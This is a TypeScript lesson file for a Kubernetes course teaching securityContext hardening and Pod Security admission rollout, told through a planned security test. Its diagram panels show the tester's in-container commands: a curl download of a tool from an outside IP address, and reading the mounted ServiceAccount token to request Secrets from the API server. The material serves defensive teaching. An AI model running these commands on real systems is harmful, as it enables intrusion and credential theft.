import { defineLesson } from '@/content/types';
import type { DiagramNode } from '@/engine/diagram/types';

const lines = (...l: string[]) => l.join('\n');

const IMAGE = 'registry.example.com/acme/invoice-worker:2.3.0';

/* ------------------------------------------------------------------ */
/* Diagram 1: the same bug in a default Pod and in a hardened Pod       */
/* ------------------------------------------------------------------ */

const attacker: DiagramNode = {
  id: 'attacker',
  label: 'Asha',
  sublabel: 'security test',
  kind: 'user',
  x: 80,
  y: 110,
  w: 140,
  info: 'Asha from Acme’s security team, playing an attacker. She uses a planted bug in the worker’s code to run her own commands inside the container, the way a real attacker would after finding a flaw.',
};

const worker: DiagramNode = {
  id: 'worker',
  label: 'invoice-worker',
  sublabel: 'container in billing',
  kind: 'container',
  x: 340,
  y: 110,
  w: 190,
  info: 'The billing team’s background worker, one container in a Pod in the `billing` namespace. Whatever the container is allowed to do, code running inside it is allowed to do too.',
};

const apiServer: DiagramNode = {
  id: 'api',
  label: 'API server',
  sublabel: 'kube-apiserver',
  kind: 'gateway',
  x: 640,
  y: 110,
  w: 150,
  info: 'The cluster’s front door. Any Pod that holds a ServiceAccount token can send it requests, and RBAC decides what that token may do ([Namespaces and RBAC](lesson:namespaces-and-rbac)).',
};

const files: DiagramNode = {
  id: 'fs',
  label: 'Container files',
  sublabel: 'root filesystem',
  kind: 'file',
  x: 340,
  y: 270,
  w: 180,
  info: 'The container’s own filesystem: the app’s code, system programs such as `sh` and `curl`, and folders like `/tmp`. By default it’s writable, so code inside can add or change files.',
};

/* ------------------------------------------------------------------ */
/* Diagram 2: rolling Pod Security out on the billing namespace         */
/* ------------------------------------------------------------------ */

const meera: DiagramNode = {
  id: 'meera',
  label: 'Meera',
  sublabel: 'billing team',
  kind: 'user',
  x: 80,
  y: 80,
  w: 130,
  info: 'Meera, a developer on the billing team. She deploys `invoice-worker` with `kubectl apply` and reads whatever the API server prints back.',
};

const devUser: DiagramNode = {
  id: 'dev',
  label: 'Dev',
  sublabel: 'platform',
  kind: 'user',
  x: 80,
  y: 260,
  w: 130,
  info: 'Dev, Acme’s platform engineer. Dev owns the namespace labels that choose the Pod Security level.',
};

const psaApi: DiagramNode = {
  id: 'api',
  label: 'API server',
  sublabel: 'Pod Security admission',
  kind: 'gateway',
  x: 340,
  y: 170,
  w: 190,
  info: 'The API server, with the built-in Pod Security admission controller. For every Pod (and, in warn and audit modes, every workload object) in `billing`, it reads the namespace labels and checks the spec against the chosen level.',
};

const rsCtrl: DiagramNode = {
  id: 'rs',
  label: 'ReplicaSet controller',
  sublabel: 'creates the Pods',
  kind: 'service',
  x: 620,
  y: 80,
  w: 210,
  info: 'The control loop that creates Pods from a ReplicaSet’s template ([desired state and controllers](lesson:desired-state-and-controllers)). Its create requests go through admission like anyone else’s, so a rejected Pod shows up as an event on the ReplicaSet.',
};

const pods: DiagramNode = {
  id: 'pods',
  label: 'Running Pods',
  sublabel: 'invoice-worker',
  kind: 'container',
  x: 620,
  y: 260,
  w: 180,
  info: 'The `invoice-worker` Pods that exist in `billing`. Pod Security checks a Pod only when it’s created or updated, so Pods that are already running are never evicted by a label change.',
};

/* ------------------------------------------------------------------ */
/* Code and panels                                                      */
/* ------------------------------------------------------------------ */

const defaultPodSpec = `apiVersion: v1
kind: Pod
metadata:
  name: invoice-worker-7f9c6d5b8-q4tzn
  namespace: billing
spec:
  containers:
  - name: worker
    image: ${IMAGE}
# no securityContext anywhere`;

const hardenedSpec = `spec:
  automountServiceAccountToken: false
  securityContext:              # Pod level: every container
    runAsNonRoot: true
    runAsUser: 1000
    runAsGroup: 1000
    seccompProfile:
      type: RuntimeDefault
  containers:
  - name: worker
    image: ${IMAGE}
    securityContext:            # container level
      allowPrivilegeEscalation: false
      readOnlyRootFilesystem: true
      capabilities:
        drop: ["ALL"]
    volumeMounts:
    - name: tmp
      mountPath: /tmp
  volumes:
  - name: tmp
    emptyDir: {}`;

const hardenedPodLevel = `spec:
  automountServiceAccountToken: false
  securityContext:
    runAsNonRoot: true
    runAsUser: 1000
    runAsGroup: 1000
    seccompProfile:
      type: RuntimeDefault`;

const hardenedContainerLevel = `containers:
- name: worker
  securityContext:
    allowPrivilegeEscalation: false
    readOnlyRootFilesystem: true
    capabilities:
      drop: ["ALL"]
  volumeMounts:
  - { name: tmp, mountPath: /tmp }
# volumes: - { name: tmp, emptyDir: {} }`;

const warningOutput = `$ kubectl apply -f invoice-worker.yaml
Warning: would violate PodSecurity "restricted:latest":
allowPrivilegeEscalation != false (container "worker" must set
securityContext.allowPrivilegeEscalation=false), unrestricted
capabilities (container "worker" must set
securityContext.capabilities.drop=["ALL"]), runAsNonRoot !=
true (pod or container "worker" must set
securityContext.runAsNonRoot=true), seccompProfile (pod or
container "worker" must set securityContext.seccompProfile.type
to "RuntimeDefault" or "Localhost")
deployment.apps/invoice-worker created`;

const billingLabels = `apiVersion: v1
kind: Namespace
metadata:
  name: billing
  labels:
    # Reject only what baseline forbids
    pod-security.kubernetes.io/enforce: baseline
    pod-security.kubernetes.io/enforce-version: latest
    # Report everything restricted would forbid
    pod-security.kubernetes.io/warn: restricted
    pod-security.kubernetes.io/warn-version: latest
    pod-security.kubernetes.io/audit: restricted
    pod-security.kubernetes.io/audit-version: latest`;

export default defineLesson({
  blocks: [
    {
      kind: 'text',
      text: 'It’s Wednesday afternoon, and Asha from Acme’s security team is running a planned test. She was given one thing: a bug in the billing team’s `invoice-worker` that lets her run commands inside its container. Within ten minutes she posts her notes in the team chat. She’s root. She downloaded her own tools into the container. She found a ServiceAccount token and used it to call the Kubernetes API.\n\nNothing she did was clever. The `billing` namespace has no Pod Security labels, and the worker’s manifest sets no security options, so the container runs with Kubernetes’ defaults. The `notes` namespace, which enforces the restricted level, would have stopped most of it.\n\nIn [Namespaces and RBAC](lesson:namespaces-and-rbac) you saw the guard turn away a privileged Pod. This lesson opens the guard’s rule book: what a container may do by default, the settings that take each power away, and how to roll the rules out without breaking a running team.',
    },
    {
      kind: 'callout',
      tone: 'analogy',
      title: 'The visitor form at the office gate',
      text: 'Back to the shared office building. Every visitor fills in a form at the gate: which badge they want, which tools they’re bringing, whether they need to go anywhere besides their own floor. The guard reads the form and checks it against that floor’s rule card.\n\nThere are three rule cards. Maintenance contractors on the plant-room floor get "anything goes". Most floors use "no master keys, no gas cylinders". The floors with the safes use the strictest card: visitor badge only, empty hands, and nothing that could let you move up a level.',
    },
    {
      kind: 'table',
      caption: 'The gate, mapped to Kubernetes.',
      columns: ['At the office gate', 'In Kubernetes'],
      rows: [
        ['The visitor form', 'The Pod’s `securityContext` fields'],
        ['A visitor badge, not a master key', '`runAsNonRoot` and a non-zero `runAsUser`'],
        ['Empty hands', '`capabilities: drop: ["ALL"]`'],
        ['No moving up a level', '`allowPrivilegeEscalation: false`'],
        ['The three rule cards', 'The Pod Security Standards: privileged, baseline, restricted'],
        ['Which card each floor uses', 'Labels on the namespace'],
        ['The guard who checks the form', 'Pod Security admission'],
      ],
    },
    {
      kind: 'terms',
      items: [
        { term: 'securityContext', meaning: 'A block in a Pod spec that sets security options, such as which user the process runs as. It can be set for the whole Pod and for each container.' },
        { term: 'Capability', meaning: 'One piece of root’s power in Linux, such as changing file owners. Each can be granted or withheld on its own.' },
        { term: 'Seccomp profile', meaning: 'A Linux kernel filter that limits which system calls a process may make. A system call is a request to the kernel, such as "open this file".' },
        { term: 'Pod Security Standards', meaning: 'Three levels written by the Kubernetes project, from most to least permissive: privileged, baseline and restricted.' },
        { term: 'Pod Security admission', meaning: 'The built-in admission controller that checks Pods against those levels, chosen per namespace with labels.' },
        { term: 'Policy engine', meaning: 'An add-on admission controller, such as Kyverno or Gatekeeper, that checks objects against rules you write yourself.' },
      ],
    },
    { kind: 'heading', text: 'What a container may do by default' },
    {
      kind: 'text',
      text: 'Start with the blank form. When a Pod spec says nothing about security, Kubernetes doesn’t fill in safe values. It takes whatever the image and the container runtime give it. The [Container security](lesson:docker/container-security) lesson explains each of these powers in detail; here’s what they look like in a Pod.',
    },
    {
      kind: 'table',
      caption: 'A container with no securityContext, on a typical cluster.',
      columns: ['Setting', 'Default', 'Why it matters'],
      rows: [
        ['User', 'Whatever the image says, and many images say root (UID 0)', 'UID 0 in the container is UID 0 to the node’s kernel, kept in check only by a few fences'],
        ['Capabilities', 'The runtime’s default set: 14 with containerd, the same list Docker uses', 'Includes `CHOWN`, `SETUID` and `NET_RAW`, which a web app rarely needs'],
        ['Privilege escalation', 'Allowed', 'A setuid program can raise a process’s privileges'],
        ['Root filesystem', 'Writable', 'Code inside can download tools or change the app'],
        ['Seccomp', '`Unconfined`, unless the kubelet’s `seccompDefault` option is turned on', 'Every system call is open, including rarely used ones that have had kernel bugs'],
        ['ServiceAccount token', 'Mounted into every container', 'A credential for the API server is sitting in a file'],
      ],
    },
    {
      kind: 'text',
      text: 'The seccomp row surprises people who come from Docker. Docker applies its default seccomp profile to every container unless you opt out. Kubernetes doesn’t, unless a cluster admin turns on the kubelet’s `seccompDefault` setting, or the Pod asks for `RuntimeDefault` itself.\n\nLet’s replay Asha’s test step by step, then run it again against the same image with the settings this lesson covers.',
    },
    {
      kind: 'diagram',
      diagram: {
        title: 'One bug, with default settings and with a hardened Pod',
        width: 800,
        height: 340,
        nodes: [attacker, worker, apiServer, files],
        edges: [
          { id: 'at-w', from: 'attacker', to: 'worker' },
          { id: 'w-api', from: 'worker', to: 'api' },
          { id: 'w-fs', from: 'worker', to: 'fs' },
        ],
        groups: [{ id: 'cluster', label: 'Acme’s cluster', x: 200, y: 30, w: 585, h: 290 }],
        steps: [
          {
            title: 'A Pod with a blank form',
            caption: 'Here is `invoice-worker` as the billing team deployed it: one container, no `securityContext`. Asha has a bug that lets her run commands inside it. Let’s see what the defaults let her do.',
            focus: ['worker'],
            nodeState: { worker: { badge: 'defaults' } },
            inspect: [{ label: 'Pod spec (trimmed)', content: defaultPodSpec, language: 'yaml' }],
          },
          {
            title: 'The exploit lands, as root',
            caption: 'Her first command asks who she is. The image never set a user, so the process runs as root, UID 0.',
            focus: ['attacker', 'worker'],
            activeEdges: ['at-w'],
            nodeState: { worker: { tone: 'warn', badge: 'uid 0' } },
            packets: [
              { path: ['attacker', 'worker'], label: 'exploit', tone: 'error' },
              { path: ['worker', 'attacker'], label: 'uid=0(root)', tone: 'response', delay: 1 },
            ],
            inspect: [{ label: 'Inside the container', content: lines('$ id', 'uid=0(root) gid=0(root) groups=0(root)') }],
          },
          {
            title: 'Root still has capabilities',
            caption: 'She reads the process’s capability sets. The effective set holds the runtime’s 14 defaults, so she can change file owners, switch users and open raw network sockets.',
            focus: ['worker'],
            nodeState: { worker: { tone: 'warn', badge: '14 capabilities' } },
            inspect: [{ label: 'Inside the container', content: lines('$ grep -E "CapEff|NoNewPrivs" /proc/self/status', 'CapEff:\t00000000a80425fb', 'NoNewPrivs:\t0') }],
          },
          {
            title: 'She writes her own tools',
            caption: 'The root filesystem is writable, so she downloads a scanning tool into `/usr/local/bin` and makes it executable. She could also change the app’s own code so it keeps working for her.',
            focus: ['worker', 'fs'],
            activeEdges: ['w-fs'],
            nodeState: { worker: { tone: 'warn', badge: 'uid 0' }, fs: { tone: 'error', badge: 'written' } },
            packets: [{ path: ['worker', 'fs'], label: 'write tool', tone: 'error' }],
            inspect: [{ label: 'Inside the container', content: lines('$ curl -so /usr/local/bin/scan http://203.0.113.50/scan', '$ chmod +x /usr/local/bin/scan', '$ ls -l /usr/local/bin/scan', '-rwxr-xr-x 1 root root 4318208 Dec  2 14:07 scan') }],
          },
          {
            title: 'She finds a token and calls the API',
            caption: 'A ServiceAccount token is mounted in every container by default. She sends it to the API server and asks for the Secrets in `billing`.',
            focus: ['worker', 'api'],
            activeEdges: ['w-api'],
            nodeState: { worker: { tone: 'warn', badge: 'has a token' } },
            packets: [{ path: ['worker', 'api'], label: 'GET secrets', tone: 'error' }],
            inspect: [{ label: 'Inside the container', content: lines('$ cd /var/run/secrets/kubernetes.io/serviceaccount', '$ ls', 'ca.crt  namespace  token', '$ API=https://kubernetes.default.svc', '$ curl -s --cacert ca.crt \\', '    -H "Authorization: Bearer $(cat token)" \\', '    $API/api/v1/namespaces/billing/secrets') }],
          },
          {
            title: 'RBAC says no, this time',
            caption: 'The Pod runs as the `default` ServiceAccount, which has no permissions, so the answer is `403 Forbidden`. RBAC saved the day here. But if anyone ever grants that ServiceAccount more, the token is already waiting in the file.',
            focus: ['worker', 'api'],
            activeEdges: ['w-api'],
            nodeState: { api: { tone: 'ok', badge: '403' }, worker: { tone: 'warn', badge: 'has a token' } },
            packets: [{ path: ['api', 'worker'], label: '403 Forbidden', tone: 'error' }],
            inspect: [{ label: 'API response (trimmed)', content: lines('{ "kind": "Status", "status": "Failure",', '  "message": "secrets is forbidden: User', '    \\"system:serviceaccount:billing:default\\"', '    cannot list resource \\"secrets\\" ...",', '  "code": 403 }'), language: 'text' }],
          },
          {
            title: 'The same Pod, with a filled-in form',
            caption: 'Now the billing team adds a `securityContext` and turns off the token. Same image, same bug. The next steps replay Asha’s test against it.',
            focus: ['worker'],
            nodeState: { worker: { tone: 'ok', badge: 'hardened' } },
            inspect: [
              { label: 'Pod level', content: hardenedPodLevel, language: 'yaml' },
              { label: 'Container level', content: hardenedContainerLevel, language: 'yaml' },
            ],
          },
          {
            title: 'The exploit still lands, as UID 1000',
            caption: 'Hardening doesn’t fix the bug, so she can still run commands. But they run as UID 1000, the image’s ordinary `node` user.',
            focus: ['attacker', 'worker'],
            activeEdges: ['at-w'],
            nodeState: { worker: { tone: 'warn', badge: 'uid 1000' } },
            packets: [
              { path: ['attacker', 'worker'], label: 'exploit', tone: 'error' },
              { path: ['worker', 'attacker'], label: 'uid=1000', tone: 'response', delay: 1 },
            ],
            inspect: [{ label: 'Inside the container', content: lines('$ id', 'uid=1000(node) gid=1000(node) groups=1000(node)') }],
          },
          {
            title: 'No capabilities, no ladder',
            caption: 'The effective set is empty, and `NoNewPrivs: 1` means setuid programs can’t lift her back to root. Even a process that somehow became root would have no capabilities to use.',
            focus: ['worker'],
            nodeState: { worker: { tone: 'ok', badge: '0 capabilities' } },
            inspect: [{ label: 'Inside the container', content: lines('$ grep -E "CapEff|CapBnd|NoNewPrivs" /proc/self/status', 'CapEff:\t0000000000000000', 'CapBnd:\t0000000000000000', 'NoNewPrivs:\t1') }],
          },
          {
            title: 'The files stay as they were',
            caption: 'Writing a tool or changing the code fails: the root filesystem is read-only. She can still write in `/tmp`, the one `emptyDir` the app needs for scratch files, and that folder disappears with the Pod.',
            focus: ['worker', 'fs'],
            activeEdges: ['w-fs'],
            nodeState: { worker: { tone: 'warn', badge: 'uid 1000' }, fs: { tone: 'ok', badge: 'read-only' } },
            packets: [{ path: ['worker', 'fs'], label: 'write tool', tone: 'error' }],
            inspect: [{ label: 'Inside the container', content: lines('$ touch /usr/local/bin/scan', "touch: cannot touch '/usr/local/bin/scan':", '    Read-only file system', '$ touch /app/worker.js', "touch: cannot touch '/app/worker.js':", '    Read-only file system') }],
          },
          {
            title: 'No token to steal',
            caption: 'With `automountServiceAccountToken: false`, there is no credential in the container. Asha has nothing to send to the API server.',
            focus: ['worker', 'api'],
            nodeState: { worker: { tone: 'ok', badge: 'no token' }, api: { tone: 'ok', badge: 'out of reach' } },
            inspect: [{ label: 'Inside the container', content: lines('$ ls /var/run/secrets/kubernetes.io/serviceaccount', "ls: cannot access '/var/run/secrets/kubernetes.io/", "serviceaccount': No such file or directory") }],
          },
          {
            title: 'Contained, not cured',
            caption: 'The bug is still there, and Asha can do whatever the worker itself does, such as reading the invoices it processes. What she lost is everything beyond that: root, capabilities, new files and the API token.',
            focus: ['attacker', 'worker', 'fs', 'api'],
            nodeState: { worker: { tone: 'warn', badge: 'contained' }, fs: { tone: 'ok', badge: 'read-only' }, api: { tone: 'ok', badge: 'out of reach' } },
          },
        ],
      },
    },
    {
      kind: 'text',
      text: '**The defaults are built for "it runs", not for "it’s safe". You have to fill in the form.**',
    },
    { kind: 'heading', text: 'The securityContext, field by field' },
    {
      kind: 'text',
      text: 'Here’s the form the billing team filled in. A `securityContext` can sit in two places. At the **Pod level** (`spec.securityContext`) it applies to every container in the Pod. At the **container level** (`spec.containers[*].securityContext`) it applies to one container, and when both set the same field, the container’s value wins. Some fields exist only at one level: `allowPrivilegeEscalation`, `readOnlyRootFilesystem` and `capabilities` are container-level only.',
    },
    {
      kind: 'code',
      language: 'yaml',
      caption: 'The Pod template of the hardened invoice-worker Deployment. It meets the restricted level.',
      code: hardenedSpec,
    },
    {
      kind: 'table',
      columns: ['Field', 'What it does', 'What can break'],
      rows: [
        ['`runAsNonRoot: true`', 'The kubelet refuses to start the container if it would run as UID 0', 'Images that run as root fail to start, which is the point'],
        ['`runAsUser: 1000`', 'Runs the process as this user ID, overriding the image', 'Files the app writes must be writable by that user'],
        ['`seccompProfile: RuntimeDefault`', 'Applies the container runtime’s default seccomp filter', 'Very rarely, an app that uses an unusual system call'],
        ['`allowPrivilegeEscalation: false`', 'Sets the kernel’s no-new-privileges flag, so setuid programs can’t raise privileges', '`su` and `sudo` stop working'],
        ['`capabilities: drop: ["ALL"]`', 'Removes every capability, even from a process that becomes root', 'An app that truly needs a capability must add it back by name; restricted allows only `NET_BIND_SERVICE`'],
        ['`readOnlyRootFilesystem: true`', 'Mounts the container’s root filesystem read-only', 'Every folder the app writes to needs a volume, such as an `emptyDir`'],
      ],
    },
    {
      kind: 'text',
      text: 'Two fields work as a pair. `runAsNonRoot` is a check: it makes the kubelet verify the user before starting the container. `runAsUser` is a choice: it sets the user. Setting the check without the choice is a common trap, as the next question shows.\n\nThe `emptyDir` at `/tmp` is what makes the read-only root filesystem livable. An `emptyDir` is an empty folder created for the Pod and deleted with it. Many Node.js libraries write temporary files, so the worker gets exactly one writable place, and nowhere else.\n\n**Set the check and the choice: `runAsNonRoot` to refuse root, `runAsUser` to pick who runs instead.**',
    },
    {
      kind: 'think',
      question: 'Meera adds only `runAsNonRoot: true` to the worker, and leaves out `runAsUser`. The image’s Dockerfile ends with `USER node`. The Pod never starts. Why?',
      answer: 'The kubelet has to prove the user isn’t root, and `node` is a name, not a number. It can’t tell from a name whether the user is UID 0, so it refuses to start the container. The Pod shows `CreateContainerConfigError`, and `kubectl describe pod` says the container "has runAsNonRoot and image has non-numeric user (node), cannot verify user is non-root". The fix is `runAsUser: 1000` in the Pod spec, or `USER 1000` in the Dockerfile. An image that runs as root fails the same check with a different message: "container has runAsNonRoot and image will run as root".',
    },
    { kind: 'heading', text: 'Three rule cards: the Pod Security Standards' },
    {
      kind: 'text',
      text: 'A form only helps if someone checks it. Asking every team to remember six fields doesn’t scale, so the Kubernetes project wrote the rules down once, as three levels. Each level includes everything the one before it forbids.\n\n**Privileged** forbids nothing. It’s for system agents run by trusted admins, such as a network plugin that must change the node’s routing. **Baseline** blocks the known ways to take over a node: privileged containers, sharing the node’s network or process namespaces, `hostPath` volumes, host ports, and adding capabilities beyond a safe default list. Most apps pass it without changes. **Restricted** adds the form’s fields: non-root, no privilege escalation, all capabilities dropped and a seccomp profile. It also allows only a short list of volume types, such as `configMap`, `secret`, `emptyDir` and `persistentVolumeClaim`.',
    },
    {
      kind: 'table',
      caption: 'Where three Pods from this course land.',
      columns: ['Pod', 'Baseline', 'Restricted'],
      rows: [
        ['Default `invoice-worker` (no securityContext)', 'Passes: it asks for nothing dangerous', 'Fails four checks: privilege escalation, capabilities, runAsNonRoot, seccomp'],
        ['Hardened `invoice-worker`', 'Passes', 'Passes'],
        ['Rohan’s `debug-tools` with `privileged: true`', 'Fails', 'Fails'],
      ],
    },
    {
      kind: 'text',
      text: 'Look at the first row. Baseline doesn’t stop Asha’s test, because the default Pod never *asked* for anything dangerous. It just didn’t give anything up. Baseline stops Pods that reach for the node. Restricted makes Pods give up the powers they get without asking. (`readOnlyRootFilesystem` and turning off the token aren’t part of any level, so you add those yourself.)\n\n**Baseline stops Pods that ask for too much. Restricted makes them give back what they got for free.**',
    },
    { kind: 'heading', text: 'The guard: enforce, warn and audit' },
    {
      kind: 'text',
      text: 'Pod Security admission reads the level from labels on the namespace, in three modes, as you saw in [Namespaces and RBAC](lesson:namespaces-and-rbac). **Enforce** rejects a violating Pod. **Warn** lets it through and prints a warning to whoever sent the request. **Audit** lets it through and adds an annotation to the request’s entry in the audit log. Each mode has its own level and an optional `-version` label that pins the rules to a Kubernetes minor version, such as `v1.37`, or to `latest`.\n\nOne difference between the modes matters a lot. Warn and audit also check **workload objects**, such as Deployments, Jobs and CronJobs, by looking at their Pod templates. Enforce checks **only Pods**. So enforce accepts a bad Deployment; it’s the Pods the Deployment tries to create that get rejected.',
    },
    {
      kind: 'text',
      text: 'Dev can’t switch `billing` straight to restricted: the team’s new Pods would start failing. So Dev starts gently, with the label set the Kubernetes docs show for this situation: enforce the level the namespace already meets, and warn and audit at the level you want next.',
    },
    {
      kind: 'code',
      language: 'yaml',
      caption: 'The billing namespace during the move: baseline is enforced, restricted is reported.',
      code: billingLabels,
    },
    {
      kind: 'text',
      text: 'Meera applies the old `invoice-worker` Deployment, still without a `securityContext`. Enforce doesn’t check Deployments, so it’s created. But the warn mode prints this.',
    },
    {
      kind: 'code',
      language: 'bash',
      caption: 'The warning kubectl prints. The API server sends it in a `Warning` HTTP header, and kubectl shows it on stderr.',
      code: warningOutput,
    },
    {
      kind: 'text',
      text: 'Read it from the left. `would violate` means the request was let through; an enforce rejection says `is forbidden: violates` instead. `"restricted:latest"` names the level and version it was checked against. Then comes one entry per failed check, in the form `short name (who must set what)`. Each entry names the exact field to add, and the last line confirms the Deployment was created anyway.\n\nNow watch the whole move, including the day Dev turns enforce up to restricted.',
    },
    {
      kind: 'diagram',
      diagram: {
        title: 'Moving the billing namespace to restricted',
        width: 800,
        height: 340,
        nodes: [meera, devUser, psaApi, rsCtrl, pods],
        edges: [
          { id: 'm-api', from: 'meera', to: 'api' },
          { id: 'd-api', from: 'dev', to: 'api' },
          { id: 'rs-api', from: 'rs', to: 'api', both: true },
          { id: 'api-pods', from: 'api', to: 'pods' },
        ],
        steps: [
          {
            title: 'Enforce baseline, warn restricted',
            caption: 'The `billing` namespace enforces baseline and warns and audits at restricted. Every Pod request in it now passes through both checks.',
            focus: ['api'],
            nodeState: { api: { badge: 'baseline' } },
            inspect: [{ label: 'Namespace labels (trimmed)', content: lines('pod-security.kubernetes.io/enforce: baseline', 'pod-security.kubernetes.io/warn: restricted', 'pod-security.kubernetes.io/audit: restricted'), language: 'yaml' }],
          },
          {
            title: 'Meera applies the old Deployment',
            caption: 'Her Deployment has no `securityContext` in its Pod template. kubectl sends it to the API server.',
            focus: ['meera', 'api'],
            activeEdges: ['m-api'],
            packets: [{ path: ['meera', 'api'], label: 'apply Deployment' }],
          },
          {
            title: 'Created, with a warning',
            caption: 'Warn checks the Pod template against restricted and finds four problems. Enforce doesn’t check Deployments at all. So the Deployment is stored, and Meera sees the warning on her screen.',
            focus: ['meera', 'api'],
            activeEdges: ['m-api'],
            nodeState: { api: { tone: 'warn', badge: 'warned' }, meera: { tone: 'warn', badge: 'warning' } },
            packets: [{ path: ['api', 'meera'], label: 'created + warning', tone: 'response' }],
            inspect: [{ label: 'kubectl output (trimmed)', content: lines('Warning: would violate PodSecurity "restricted:latest":', 'allowPrivilegeEscalation != false (...), unrestricted', 'capabilities (...), runAsNonRoot != true (...),', 'seccompProfile (...)', 'deployment.apps/invoice-worker created'), language: 'text' }],
          },
          {
            title: 'The Pods pass baseline',
            caption: 'The Deployment controller creates a ReplicaSet, and the ReplicaSet controller asks for three Pods. Enforce checks each against baseline, and they pass: nothing in them reaches for the node. Audit records the restricted violations in the audit log.',
            focus: ['rs', 'api'],
            activeEdges: ['rs-api'],
            nodeState: { api: { tone: 'ok', badge: 'baseline OK' } },
            packets: [
              { path: ['rs', 'api'], label: 'create Pod x3' },
              { path: ['api', 'rs'], label: '201 Created', tone: 'response', delay: 1 },
            ],
          },
          {
            title: 'Three Pods running',
            caption: 'The Pods are stored, scheduled and started. The worker runs as before, root and all, and the warning is the only sign of trouble.',
            focus: ['api', 'pods'],
            activeEdges: ['api-pods'],
            nodeState: { pods: { tone: 'warn', badge: '3 running' } },
            packets: [{ path: ['api', 'pods'], label: 'start 3 Pods', tone: 'data' }],
          },
          {
            title: 'Dev tries restricted, as a dry run',
            caption: 'Two weeks later, Dev tests the next step with `--dry-run=server`. The API server checks the running Pods in `billing` against restricted and warns about the ones that would fail. Pods with the same problems share one line. Nothing is changed.',
            focus: ['dev', 'api'],
            activeEdges: ['d-api'],
            nodeState: { api: { tone: 'warn', badge: 'dry run' }, pods: { tone: 'warn', badge: '3 running' } },
            packets: [
              { path: ['dev', 'api'], label: 'label --dry-run' },
              { path: ['api', 'dev'], label: '3 Pods would fail', tone: 'response', delay: 1 },
            ],
            inspect: [
              { label: 'Command', content: lines('$ kubectl label --dry-run=server --overwrite ns billing \\', '    pod-security.kubernetes.io/enforce=restricted') },
              { label: 'Output (wrapped)', language: 'text', content: lines('Warning: existing pods in namespace "billing" violate the', 'new PodSecurity enforce level "restricted:latest"', 'Warning: invoice-worker-7f9c6d5b8-q4tzn (and 2 other pods):', 'allowPrivilegeEscalation != false, unrestricted', 'capabilities, runAsNonRoot != true, seccompProfile', 'namespace/billing labeled (server dry run)') },
            ],
          },
          {
            title: 'Enforce restricted goes on',
            caption: 'Meera promises a fix, and Dev applies the label for real. The running Pods are not touched: Pod Security checks Pods only when they’re created or updated, so it never evicts anything.',
            focus: ['dev', 'api', 'pods'],
            activeEdges: ['d-api'],
            nodeState: { api: { badge: 'restricted' }, pods: { tone: 'warn', badge: 'still running' } },
            packets: [
              { path: ['dev', 'api'], label: 'enforce=restricted' },
              { path: ['api', 'dev'], label: 'labeled', tone: 'response', delay: 1 },
            ],
          },
          {
            title: 'A new rollout, and the Pod is rejected',
            caption: 'Before the fix lands, someone changes an environment variable, which starts a rollout. The new ReplicaSet asks for a Pod. Enforce checks it against restricted and rejects it with `403 Forbidden`.',
            focus: ['rs', 'api'],
            activeEdges: ['rs-api'],
            nodeState: { api: { tone: 'error', badge: 'rejected' }, rs: { tone: 'error', badge: 'FailedCreate' } },
            packets: [
              { path: ['rs', 'api'], label: 'create Pod' },
              { path: ['api', 'rs'], label: '403 Forbidden', tone: 'error', delay: 1 },
            ],
            inspect: [{ label: 'ReplicaSet event (wrapped)', content: lines('Warning  FailedCreate  replicaset-controller', 'Error creating: pods "invoice-worker-6c4d8b7f9-..." is', 'forbidden: violates PodSecurity "restricted:latest":', 'allowPrivilegeEscalation != false (...), ...'), language: 'text' }],
          },
          {
            title: 'The rollout stalls safely',
            caption: 'The controller keeps retrying and keeps failing. The old Pods keep serving, because the rollout removes them only as new Pods become ready. `kubectl rollout status` waits, and the event above explains why.',
            focus: ['rs', 'pods'],
            nodeState: { rs: { tone: 'error', badge: 'new: 0 Pods' }, pods: { tone: 'warn', badge: 'old: 3 running' } },
            inspect: [{ label: 'kubectl get rs (trimmed)', content: lines('$ kubectl get rs -n billing', 'NAME                       DESIRED   CURRENT   READY', 'invoice-worker-6c4d8b7f9   1         0         0', 'invoice-worker-7f9c6d5b8   3         3         3') }],
          },
          {
            title: 'Meera adds the securityContext',
            caption: 'Meera applies the hardened Pod template. This time warn finds nothing to report, so the Deployment is updated with no warning, and a fresh rollout begins.',
            focus: ['meera', 'api'],
            activeEdges: ['m-api'],
            nodeState: { meera: { tone: 'ok', badge: 'no warning' }, pods: { tone: 'warn', badge: 'old: 3 running' } },
            packets: [
              { path: ['meera', 'api'], label: 'apply fixed' },
              { path: ['api', 'meera'], label: 'configured', tone: 'response', delay: 1 },
            ],
            inspect: [{ label: 'kubectl output', content: lines('$ kubectl apply -f invoice-worker.yaml', 'deployment.apps/invoice-worker configured') }],
          },
          {
            title: 'The new Pods pass restricted',
            caption: 'The ReplicaSet controller asks for a Pod from the new template. Enforce checks it against restricted, and every check passes.',
            focus: ['rs', 'api'],
            activeEdges: ['rs-api'],
            nodeState: { api: { tone: 'ok', badge: 'restricted OK' }, rs: { tone: 'ok', badge: 'creating' } },
            packets: [
              { path: ['rs', 'api'], label: 'create Pod' },
              { path: ['api', 'rs'], label: '201 Created', tone: 'response', delay: 1 },
            ],
          },
          {
            title: 'Fully on the strictest card',
            caption: 'The rollout replaces the old Pods one by one as the new ones become ready. Now every Pod in `billing` runs as UID 1000 with no capabilities, and enforce will reject any Pod that drifts back.',
            focus: ['api', 'pods'],
            activeEdges: ['api-pods'],
            nodeState: { api: { tone: 'ok', badge: 'restricted' }, rs: { tone: 'ok', badge: 'rolled out' }, pods: { tone: 'ok', badge: '3 hardened' } },
            packets: [{ path: ['api', 'pods'], label: 'start Pods', tone: 'data' }],
          },
        ],
      },
    },
    {
      kind: 'text',
      text: 'The pattern is worth copying. Warn and audit first, at the level you want. Fix what they report. Dry-run the enforce change. Then turn it on, knowing running Pods won’t be evicted, but the next rollout will need the fix.\n\n**Warn tells the person. Audit tells the log. Enforce tells the Pod no.**',
    },
    {
      kind: 'callout',
      tone: 'note',
      title: 'Exemptions',
      text: 'Some Pods really need the node: network plugins, storage drivers, log collectors. Their namespaces get `enforce: privileged`. Cluster admins can also exempt requests in the admission controller’s own configuration file, by username, by RuntimeClass or by namespace. An exemption there is stronger than a label, because someone who can edit the namespace can’t undo it.',
    },
    {
      kind: 'think',
      question: 'Kabir has `edit` rights in `billing`. To get a privileged debugging Pod in, he wants to change the namespace label to `enforce: privileged`. Can he?',
